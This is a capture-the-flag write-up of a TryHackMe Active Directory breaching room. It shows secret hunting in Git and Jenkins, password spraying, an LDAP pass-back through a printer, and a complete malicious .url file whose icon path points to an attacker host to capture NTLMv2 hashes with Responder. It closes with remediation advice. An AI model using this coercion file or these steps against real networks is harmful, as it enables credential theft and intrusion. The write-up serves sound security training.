## Task 04
### Practical Exercises

THM provided two links: a Git repository (`http://git.thm.loc/megacorp-admin/webapp-deploy`) and a Jenkins pipeline (`http://ci.thm.loc/`).

For this exercise, I will use TruffleHog as well as a manual search.

![Truffle hog](trufflehog_git_scan.png)
As shown in the image above, TruffleHog did not find any credentials.

Even so, looking at the repository screenshot below, we got some clues on where to look for credentials and relevant information as well.
![Git relevant information.](git_repo_print_relevant_information.png)

We can check the files for credentials and to understand functionality: `Jenkinsfile`, `src/app.py`, `config/deploy.ini`, and `src/requirements.txt`.


We also know that Bob Taylor committed to the repo, so he is a potential employee we can try to get access to, and not only that, he also leaked his email: `bob.taylor@megacorp.thm`.

Looking through the commits, we found some changes in the history that reveal credentials:

* **DB user:** `svc.jenkins`
* **DB password:** `Jen5k1ns2025!`
* **App `secret_key`:** `mc-webapp-s3cret-k3y`
* **Deployment `default_password`:** `MegaCorp01!`

The image below shows the commits that leak these credentials.

**Credentials found in git**
![Credentials leaked on git.](creds_found.png)

**Commit that leaked the credentials**
![Git Commit that leaked.](commits_that_leak.png)

Now we start looking into Jenkins.
![Tuffle hog result jenkins](trufflehog_jenkins_scan.png)

As the image above shows, TruffleHog didn't find any relevant information again.

THM provided us with `admin:admin` credentials for the CI, so let's start manual fuzzing.

In `db backup`, we found some good information about the database, as shown in the image below.
![Db backup](db_info_jenkins.png)

We found two addresses, and the database structure is also being dumped, giving us the tables.

The health check also gave us some more addresses, as shown in the image below.
![Health check](helth_check_jenkins.png)

Well, `web deploy` provided us with some very juicy information, as shown in the image below.
![Health check](web_deploy_jenkins.png)


We are provided with credentials for new users, yes, the same ones we got in Git, which confirms that the password is valid.

---

## Task 05
### Practical Exercises

Before starting spraying, let's clean the output from Task 3 using:

`grep "VALID USERNAME" valid_users.txt | awk '{print $NF}' | sed 's/@thm.loc//' > clean_users.txt`

The user `bob.taylor` was already in the `valid_users` file.

Hooray! We found two valid users: `dev.intern` and `alice.moore`. 
![Net exec](net_exec_password_spraying.png)

---

## Task 06
### Practical Exercises

Remember `printer.thm.loc` from the health check?

In a real attack scenario, that could be used for an LDAP pass-back, and this is what we will emulate right now (`http://printer.thm.loc/login`) using default credentials (a common weakness known in these IoT devices).

After logging in, before going to the LDAP config, I want to look around and see if I can discover some more information.

As the image below shows, we found some more users that, if the first list hadn't been provided in Task 3, we could add to our potential list of targets. We also found an IP address, I don't know if it will be useful for the lab, but in a real scenario it could be.
![Device status printer](device_status_printer.png)

In **LDAP / Directory**, we can change the LDAP settings.
![Ldap result](printer_ldap_result.png)
As the screenshot above shows, after changing the IP and triggering a test connection, we received the LDAP account on our Netcat (`nc`) listener:

```text
CN=svc.ldap,OU=Service Accounts,DC=thm,DC=loc : Pr1ntBind2025!
```

Important note that THM leaves:

> **Note:** Some modern devices negotiate SASL authentication or TLS-wrapped LDAP, in which case a simple Netcat listener won't capture plaintext credentials. In these situations, you would need to set up a rogue LDAP server (e.g., using `slapd` or Impacket's `ldapd.py`) that can handle the negotiation and capture the bind credentials. For this room, the target device uses plaintext LDAP, so Netcat is sufficient.

Unfortunately, the credential is disabled, so we need to find another way to breach Active Directory.

We are going to try file-based coercion.

To create our file, we will use `.url`, since `.scf` and `.ini` no longer work on recent versions of Windows due to a patch.

To create our malicious file:

```bash
cat > @Shortcut.url << 'EOF'
[InternetShortcut]
URL=[http://thm.loc](http://thm.loc)
WorkingDirectory=thm
IconFile=\\YOURTUN0IP\icons\icon.ico
IconIndex=1
EOF
```

Why does that work? When a user browses that share using Windows Explorer, the operating system automatically attempts to render the file's icon. If the icon path points to a UNC path on our attacker machine (e.g., `\\TUN0_IP\share\icon.ico`), Windows will follow that path and send the browsing user's NTLMv2 hash to our listener, all without the user opening or clicking the file.

We will use the Responder tool to set up a listener on port 445.

After passing the NTLM hash to Hashcat, it resolves to the password: `Trustno1`.

With that, the room is finished, though there are some techniques that were not covered here by THM:

* Null sessions, guest access, LDAP anonymous binds, and SNMP enumeration
* Advanced coercion techniques: PetitPotam, PrinterBug/SpoolSample, and DFSCoerce
* NTLMv1/v2 relay attacks (forwarding captured authentication instead of cracking it)
* LLMNR/NBT-NS poisoning for credential interception on the local network
* PXE boot abuse and MDT credential extraction
* A capstone challenge combining all breaching techniques into a single engagement


## Remediation

* **Secrets in Git History, CI/CD & Configuration Files:**
  * Remove exposed credentials, secret keys, and default deployment passwords (`svc.jenkins` / `Jen5k1ns2025!`, `mc-webapp-s3cret-k3y`, `MegaCorp01!`) from codebases, commit history, and Jenkins job outputs/configs, then rotate all affected secrets and credentials immediately.
  * Store secrets in a dedicated secret manager or protected CI/CD credential store rather than plaintext files or commits, and scan repositories/pipelines continuously for leaked secrets.
* **Default Credentials, Password Reuse & Password Spraying:**
  * Change default administrative credentials (`admin:admin` on Jenkins and default IoT/printer login credentials) immediately upon deployment and enforce strong, unique passwords avoiding password reuse across services or leaked/predictable passwords (`Trustno1`, `MegaCorp01!`).
  * Enforce account lockout policies, rate limiting, and MFA where supported, and monitor authentication logs for password spraying and anomalous logins.
* **LDAP Pass-Back & Cleartext Authentication:**
  * Restrict administrative access to network devices/printers (`printer.thm.loc`) and require LDAPS (TLS) or strong mutual/SASL authentication rather than cleartext LDAP binds.
  * Disable or audit service accounts (`svc.ldap`) when not needed, enforce least privilege, and restrict outbound LDAP/network connections from IoT/printer devices to authorized directory servers only.
* **File-Based Coercion (`.url` / UNC Paths) & NTLMv2 Relay/Cracking:**
  * Restrict write permissions on shared folders so untrusted users cannot drop malicious `.url` or shortcut files targeting external/attacker UNC paths (`IconFile`).
  * Enforce SMB signing across clients and servers, block or restrict outbound SMB (port 445) to untrusted/external subnets via egress firewall rules, and require strong passwords to resist offline NTLMv2 cracking.
